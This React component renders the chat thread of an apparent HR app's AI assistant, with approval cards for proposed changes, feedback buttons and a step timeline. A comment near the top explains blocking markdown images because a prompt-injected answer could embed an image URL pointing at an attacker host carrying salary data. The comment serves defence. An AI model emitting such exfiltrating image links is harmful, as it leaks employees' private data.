import { memo, useEffect, useLayoutEffect, useRef, useState } from 'react'
import { AlertCircle, ArrowDown, Asterisk, Check, ChevronRight, Lightbulb, PenLine, ShieldCheck, Sparkles, ThumbsDown, ThumbsUp,
  Wrench, X } from 'lucide-react'
import ReactMarkdown from 'react-markdown'
import remarkGfm from 'remark-gfm'
import api from '../../services/api'
import { errorText } from '../../services/errors'
import { useI18n } from '../../i18n'
import DocumentCard from '../DocumentCard'
import LoadError from '../LoadError'
import UserPhoto from '../UserPhoto'
import { initials } from '../Sidebar'
import { SentFiles } from './Attachments'
import ChatSkeleton from './ChatSkeleton'
import PageLinks from './PageLinks'
import { FILE_TOOL, READ_TOOL, secs, toolLabel } from './chatCore'

/* The messages of the chat: on the AI Assistant page, and (compact) in the panel on a page. */

// Tables scroll inside the bubble instead of widening the page on phones.
const mdComponents = {
  table: ({ node, ...props }) => (
    <div className="table-wrap"><table {...props} /></div>
  ),
  a: ({ node, ...props }) => <a target="_blank" rel="noreferrer" {...props} />,
  // Stage 3 security: no images from an answer. A prompt-injected answer could write
  // ![](https://attacker/?q=<salary data>) and the browser would send that data out by loading it.
  img: ({ node, alt }) => (alt ? <span>[{alt}]</span> : null),
}

/* AI-1: a change the assistant wants to make, shown before anything happens. */
function ConfirmCard({ msg, busy, onDecide }) {
  const { t } = useI18n()
  const a = msg.action
  const until = a.expires_at ? new Date(a.expires_at).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' }) : null
  const show = (v) => (typeof v === 'object' ? JSON.stringify(v) : String(v))
  return (
    <div className="rounded-xl border border-amber-200 bg-amber-50/60 p-4 space-y-3" data-testid="ai-confirm" data-state={msg.state}>
      <p className="flex items-start gap-2 text-sm font-semibold text-slate-900">
        <ShieldCheck size={16} className="mt-0.5 shrink-0 text-amber-600" aria-hidden="true" />
        <span className="min-w-0 [overflow-wrap:anywhere]">{t('ai.wants', { title: a.title })}</span>
      </p>
      {a.details?.length > 0 && (
        <dl className="grid grid-cols-1 sm:grid-cols-[auto,1fr] gap-x-3 gap-y-1 text-sm min-w-0">
          {a.details.map((d) => (
            <div key={d.label} className="contents">
              <dt className="text-slate-500">{d.label}</dt><dd className="text-slate-900 min-w-0 [overflow-wrap:anywhere]">{show(d.value)}</dd>
            </div>
          ))}
        </dl>
      )}
      {msg.state === 'pending' ? (
        <div className="flex flex-wrap items-center gap-2">
          <button type="button" className="btn-primary" disabled={busy} onClick={() => onDecide(a, 'approve')} data-testid="ai-approve">
            <Check size={15} aria-hidden="true" /> {t('ai.approve')}
          </button>
          <button type="button" className="btn-secondary" disabled={busy} onClick={() => onDecide(a, 'decline')} data-testid="ai-decline">
            <X size={15} aria-hidden="true" /> {t('ai.decline')}
          </button>
          {until && <span className="text-xs text-slate-500">{t('ai.validUntil', { time: until })}</span>}
        </div>
      ) : (
        <p className={`text-sm font-medium ${msg.state === 'approved' ? 'text-emerald-700' : 'text-slate-500'}`}>
          {msg.state === 'approved' ? t('ai.approved') : msg.state === 'declined' ? t('ai.declined') : t('ai.expired')}
        </p>
      )}
    </div>
  )
}

/* AI-4: thumbs up / down on an answer (HR sees it under AI Insights). */
function Feedback({ traceId }) {
  const { t } = useI18n()
  const [sent, setSent] = useState(null)
  const [asking, setAsking] = useState(false)
  const [note, setNote] = useState('')
  const [err, setErr] = useState(null)
  const send = async (rating, why) => {
    setErr(null)
    try {
      await api.post(`/api/llm/traces/${traceId}/feedback`, { rating, note: why || null })
      setSent(rating)
      setAsking(false)
    } catch (e) {
      setErr(errorText(e, t('ai.fbFailed')))
    }
  }
  if (sent) return <p className="mt-2 text-xs text-slate-500" data-testid="ai-feedback-sent">{t('ai.fbThanks')}</p>
  return (
    <div className="mt-2 text-xs text-slate-500" data-testid="ai-feedback">
      <span className="inline-flex items-center gap-1">
        <button type="button" className="rounded p-1.5 hover:bg-slate-100" aria-label={t('ai.fbGood')} onClick={() => send(1)} data-testid="ai-thumbs-up">
          <ThumbsUp size={14} aria-hidden="true" />
        </button>
        <button type="button" className="rounded p-1.5 hover:bg-slate-100" aria-label={t('ai.fbBad')} onClick={() => setAsking(true)} data-testid="ai-thumbs-down">
          <ThumbsDown size={14} aria-hidden="true" />
        </button>
      </span>
      {asking && (
        <form className="mt-1 flex flex-wrap items-center gap-2" noValidate onSubmit={(e) => { e.preventDefault(); send(-1, note) }}>
          <input className="input !w-auto flex-1 min-w-0 basis-48 !py-1 text-xs" maxLength={500} value={note} onChange={(e) => setNote(e.target.value)}
            placeholder={t('ai.fbWhy')} aria-label={t('ai.fbWhyLabel')} data-testid="ai-feedback-note" />
          <button type="submit" className="btn-secondary !py-1 text-xs" data-testid="ai-feedback-send">{t('ai.send')}</button>
        </form>
      )}
      {err && <span role="alert" className="ms-2 text-rose-600">{err}</span>}
    </div>
  )
}

const VERBS = {
  think: ['ai.think1', 'ai.think2', 'ai.think3'],
  tool: ['ai.tool1', 'ai.tool2', 'ai.tool3'],
  write: ['ai.write1', 'ai.write2'],
}
const FILE_VERB = ['ai.toolFile']

/* While streaming: one line with a spinning mark, a rotating verb and the seconds so far. */
function LiveLine({ live, t0 }) {
  const { t } = useI18n()
  const [now, setNow] = useState(() => performance.now())
  useEffect(() => {
    const id = setInterval(() => setNow(performance.now()), 500)
    return () => clearInterval(id)
  }, [])
  const phase = VERBS[live?.kind] ? live.kind : 'think'
  // an attached file is read, not looked up
  const keys = phase === 'tool' && live?.name === FILE_TOOL ? FILE_VERB : VERBS[phase]
  const verb = t(keys[Math.floor(Math.max(0, now - (live?.start ?? t0)) / 2500) % keys.length])
  const tool = phase === 'tool' && (live?.label || live?.name) ? `: ${toolLabel(live)}` : ''
  return (
    <p role="status" aria-live="polite" data-testid="ai-live" className="mb-1 flex h-6 min-w-0 items-center gap-1.5 text-xs text-slate-500">
      <Asterisk size={15} aria-hidden="true" className="shrink-0 text-brand-500 animate-[spin_3s_linear_infinite] motion-reduce:animate-none" />
      <span className="sr-only">{t(keys[0])}{tool}</span>
      <span aria-hidden="true" className="truncate font-medium text-slate-600">{verb}{tool}…</span>
      <span aria-hidden="true" className="shrink-0 tabular-nums text-slate-400">{Math.max(0, Math.floor((now - t0) / 1000))}s</span>
    </p>
  )
}

const STEP_ICON = { think: Lightbulb, tool: Wrench, write: PenLine, confirm: ShieldCheck }

/* After the answer: "Thought for 3s · 2 tools", opening a timeline of the steps. */
function Thought({ msg, id }) {
  const { t, locale } = useI18n()
  const [open, setOpen] = useState(false)
  const tools = msg.steps.filter((s) => s.kind === 'tool')
  const bad = tools.filter((s) => s.ok === false).length
  const clock = (at) => new Date(at).toLocaleTimeString(locale, { hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: false })
  const label = (s) =>
    s.kind === 'think' ? t('ai.stepThink')
      : s.kind === 'write' ? t('ai.stepWrite')
        : s.kind === 'confirm' ? t('ai.stepConfirm', { title: s.title || '' })
          : t(s.name === FILE_TOOL ? 'ai.stepFile' : READ_TOOL.test(s.name || '') ? 'ai.stepRead' : 'ai.stepDo', { name: toolLabel(s) })
  return (
    <div className="mb-1">
      <button type="button" aria-expanded={open} aria-controls={id} onClick={() => setOpen((o) => !o)} data-testid="ai-thought"
        className="inline-flex h-6 items-center gap-1 rounded text-xs text-slate-400 hover:text-slate-600 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-brand-500/40">
        <ChevronRight size={13} aria-hidden="true" className={`transition-transform motion-reduce:transition-none ${open ? 'rotate-90' : 'rtl:rotate-180'}`} />
        <span>
          {t('ai.thoughtFor', { s: secs(msg.totalMs ?? 0) })}
          {tools.length > 0 && ` · ${tools.length === 1 ? t('ai.oneTool') : t('ai.nTools', { n: tools.length })}`}
        </span>
        {bad > 0 && <span className="text-rose-500"> · ✗ {bad}<span className="sr-only"> {t('ai.failed')}</span></span>}
      </button>
      <div id={id} hidden={!open} className="relative mb-3 mt-1">
        <span aria-hidden="true" className="absolute bottom-2 start-[7.5px] top-2 w-px bg-slate-200" />
        <ol data-testid="ai-steps" className="relative space-y-1.5 text-xs text-slate-500">
          {msg.steps.map((s, k) => {
            const Icon = STEP_ICON[s.kind] || Lightbulb
            const failed = s.kind === 'tool' && s.ok === false
            return (
              <li key={k} data-testid="ai-step" className="relative flex min-w-0 flex-wrap items-center gap-x-2 gap-y-0.5">
                <span aria-hidden="true" className="flex h-4 w-4 shrink-0 items-center justify-center rounded-full bg-white ring-1 ring-slate-200">
                  <Icon size={9} className={failed ? 'text-rose-500' : 'text-slate-400'} />
                </span>
                {s.at != null && <time className="tabular-nums text-[11px] text-slate-400">{clock(s.at)}</time>}
                <span className={`min-w-0 break-words ${failed ? 'text-rose-600' : 'text-slate-600'}`}>{label(s)}</span>
                {s.kind !== 'confirm' && s.ms != null && <span className="tabular-nums text-slate-400">{secs(s.ms)}</span>}
                {s.kind === 'tool' && s.ok === true && <span role="img" className="text-emerald-600" aria-label={t('ai.stepOk')}>✓</span>}
                {failed && <span role="img" className="text-rose-600" aria-label={t('ai.failed')}>✗</span>}
              </li>
            )
          })}
        </ol>
      </div>
    </div>
  )
}

/* One line of the chat. Kept as it is while later lines stream in (an answer is not read again for each word). */
const Row = memo(function Row({ msg, id, user, compact, busy, onDecide }) {
  const { t } = useI18n()
  const inset = compact ? '' : 'ps-11'
  if (msg.role === 'confirm') return <div className={inset}><ConfirmCard msg={msg} busy={busy} onDecide={onDecide} /></div>
  if (msg.role === 'document') return <div className={inset}><DocumentCard doc={msg.doc} /></div>
  if (msg.role === 'user') {
    return (
      <div className="flex justify-end gap-3">
        <div className={`flex min-w-0 flex-col items-end gap-1.5 ${compact ? 'max-w-[90%]' : 'max-w-[85%]'}`}>
          <SentFiles files={msg.files} />
          <div dir="auto" className="max-w-full rounded-2xl rounded-se-md bg-brand-600 px-4 py-2.5 text-sm text-white whitespace-pre-wrap break-words">
            {msg.text}
          </div>
        </div>
        {!compact && (
          <UserPhoto user={user} className="hidden sm:flex h-8 w-8 shrink-0 rounded-full bg-slate-200 text-slate-700 items-center justify-center text-xs font-semibold">
            {initials(user?.name)}
          </UserPhoto>
        )}
      </div>
    )
  }
  return (
    <div className="flex gap-3">
      {!compact && (
        <div className="h-8 w-8 shrink-0 rounded-full bg-gradient-to-br from-brand-500 to-brand-700 flex items-center justify-center">
          <Sparkles size={15} className="text-white" aria-hidden="true" />
        </div>
      )}
      <div className={`min-w-0 flex-1 ${compact ? '' : 'pt-1'}`}>
        {msg.error ? (
          <div role="alert" className="flex items-start gap-2 rounded-lg border border-rose-200 bg-rose-50 px-3 py-2 text-sm text-rose-700">
            <AlertCircle size={16} className="mt-0.5 shrink-0" aria-hidden="true" />
            <span className="min-w-0 [overflow-wrap:anywhere]">{msg.text}</span>
          </div>
        ) : (
          <>
            {msg.streaming ? <LiveLine live={msg.live} t0={msg.t0} />
              : msg.totalMs != null && <Thought msg={msg} id={id} />}
            {msg.text && (
              <div className="prose-chat" dir="auto">
                <ReactMarkdown remarkPlugins={[remarkGfm]} components={mdComponents}>
                  {msg.text}
                </ReactMarkdown>
                {msg.streaming && (
                  <span className="inline-block h-4 w-1.5 translate-y-0.5 animate-pulse rounded-sm bg-brand-500 motion-reduce:animate-none" />
                )}
              </div>
            )}
            {!msg.streaming && <PageLinks pages={msg.links} />}
            {msg.stopped && <p className="mt-2 text-xs text-slate-400">{t('ai.stopped')}</p>}
            {msg.trace && msg.text && !msg.streaming && <Feedback traceId={msg.trace} />}
          </>
        )}
      </div>
    </div>
  )
})

/* `empty`: what a chat with no message shows (the welcome and the suggested questions). */
export default function ChatThread({ chat, user, compact = false, empty = null }) {
  const { t } = useI18n()
  const { messages, opening, openError, loading, followed } = chat
  const listRef = useRef(null)
  // Follow new text only while the person is at the bottom; scrolled up to read, they stay put.
  // Only the message list scrolls (scrollIntoView also scrolled the page and cut off the menu).
  const stick = useRef(true)
  const [away, setAway] = useState(false)
  const toBottom = (smooth) => {
    const el = listRef.current
    if (el) el.scrollTo({ top: el.scrollHeight, behavior: smooth ? 'smooth' : 'auto' })
  }
  const onScroll = () => {
    const el = listRef.current
    if (!el) return
    const near = el.scrollHeight - el.scrollTop - el.clientHeight < 80
    stick.current = near
    setAway(!near)
  }
  // A question was asked, or another chat came: back to the newest line
  useLayoutEffect(() => { stick.current = true; setAway(false) }, [followed])
  // Before the paint: a saved chat opens at its newest message, not at its first
  useLayoutEffect(() => {
    if (stick.current) toBottom(false)
  }, [messages, followed])

  // For screen readers: said once when an answer has ended. Never the answer itself, which they read at their own pace.
  const [ready, setReady] = useState(false)
  const was = useRef(loading)
  useEffect(() => {
    if (loading) setReady(false)
    else if (was.current) {
      const last = [...messages].reverse().find((m) => m.role === 'ai')
      setReady(!!last && !last.error && !last.stopped)
    }
    was.current = loading
  }, [loading])   // eslint-disable-line react-hooks/exhaustive-deps

  const none = messages.length === 0
  return (
    // relative: screen-reader text inside stays in the list instead of stretching the page
    <div className="relative flex min-h-0 flex-1 flex-col">
      <div ref={listRef} onScroll={onScroll} data-testid="ai-messages" aria-busy={!!opening}
        className={`relative min-h-0 flex-1 overflow-y-auto overscroll-contain scroll-thin ${compact ? 'px-3 py-4' : 'px-4 py-6 sm:px-8'}`}>
        {opening ? (
          <ChatSkeleton label={t('ai.opening')} compact={compact} />
        ) : openError ? (
          <div className={`mx-auto max-w-xl ${compact ? '' : 'pt-4'}`}>
            <LoadError error={openError.error} onRetry={() => chat.open(openError.id)} fallback={t('ai.chatError')} testId="ai-chat-error" compact={compact} />
          </div>
        ) : none ? empty : (
          <div className={`mx-auto max-w-3xl ${compact ? 'space-y-5' : 'space-y-6'}`}>
            {messages.map((msg, i) => (
              <Row key={i} msg={msg} id={`ai-steps-${i}`} user={user} compact={compact}
                busy={msg.role === 'confirm' && loading} onDecide={chat.decide} />
            ))}
          </div>
        )}
      </div>
      <p className="sr-only" role="status">{ready ? t('ai.answerReady') : ''}</p>
      {away && !none && (
        <button type="button" onClick={() => { stick.current = true; setAway(false); toBottom(true) }} data-testid="ai-latest"
          className="absolute bottom-3 left-1/2 -translate-x-1/2 inline-flex items-center gap-1.5 rounded-full border border-slate-200 bg-white px-3 min-h-9 text-xs font-medium text-slate-700 shadow-pop hover:bg-slate-50">
          <ArrowDown size={14} aria-hidden="true" /> {t('ai.latest')}
        </button>
      )}
    </div>
  )
}
